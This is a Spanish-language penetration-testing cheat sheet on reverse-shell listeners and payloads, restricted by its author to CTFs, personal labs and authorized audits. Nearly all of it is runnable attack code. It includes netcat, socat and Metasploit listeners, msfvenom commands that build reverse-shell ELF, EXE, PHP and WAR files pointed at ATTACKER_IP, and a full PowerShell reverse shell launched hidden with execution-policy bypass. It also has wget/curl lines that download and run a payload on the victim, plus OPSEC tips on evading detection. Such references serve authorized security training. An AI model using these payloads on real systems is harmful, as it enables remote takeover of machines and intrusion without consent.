---
tags: [pentest, reverse-shells, payloads, listeners, msfvenom]
---

# Listeners y Payloads

Complemento de [[Reverse Shells]] y [[Shell Upgrades]]. Solo en CTFs, labs propios o auditorías con permiso.

## Listeners

```sh
nc -lvnp 4444
rlwrap nc -lvnp 4444                  # historial y flechas
ncat -lvnp 4444
socat -d -d TCP-LISTEN:4444,reuseaddr,fork STDOUT
```

Metasploit handler:

```sh
msfconsole -q
use multi/handler
set payload linux/x64/shell_reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
run
```

## msfvenom: generar payloads

```sh
msfvenom --list payloads | grep linux

# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf

# Windows
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o m.exe

# PHP / JSP / WAR (Tomcat)
msfvenom -p php/reverse_php LHOST=ATTACKER_IP LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f war -o shell.war
```

> Los encoders (`-e`) **no** son evasión real de antivirus; en 2026 casi no sirven. La evasión es otro tema (y solo en lab).

## PowerShell

```powershell
$client = New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
  $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
  $sendback = (iex $data 2>&1 | Out-String);
  $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);
  $stream.Write($sendbyte,0,$sendbyte.Length);
}
$client.Close();
```

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -File shell.ps1
```

## Socat shells (TTY casi completa)

```sh
# en la víctima
socat TCP:ATTACKER_IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
# en el atacante
socat -d -d TCP-LISTEN:4444,reuseaddr,fork -
```

## Servir binarios al objetivo

```sh
python3 -m http.server 8000        # en tu máquina
# en la víctima:
wget http://ATTACKER_IP:8000/shell.elf && chmod +x shell.elf && ./shell.elf
curl -O http://ATTACKER_IP:8000/shell.elf
```

## OPSEC

- Un reverse shell es tráfico **saliente**: muchos firewalls lo permiten. Por eso funciona.
- Meterpreter deja huella fácil de detectar; en engagements reales usa payloads simples y limpia.
- No reutilices el mismo puerto/dominio entre clientes.
- Borra los archivos que subiste al terminar (ver [[06-POST-EXPLOITATION/Cleanup and Remediation|Cleanup]]).
- Nunca en producción ajena sin scope.
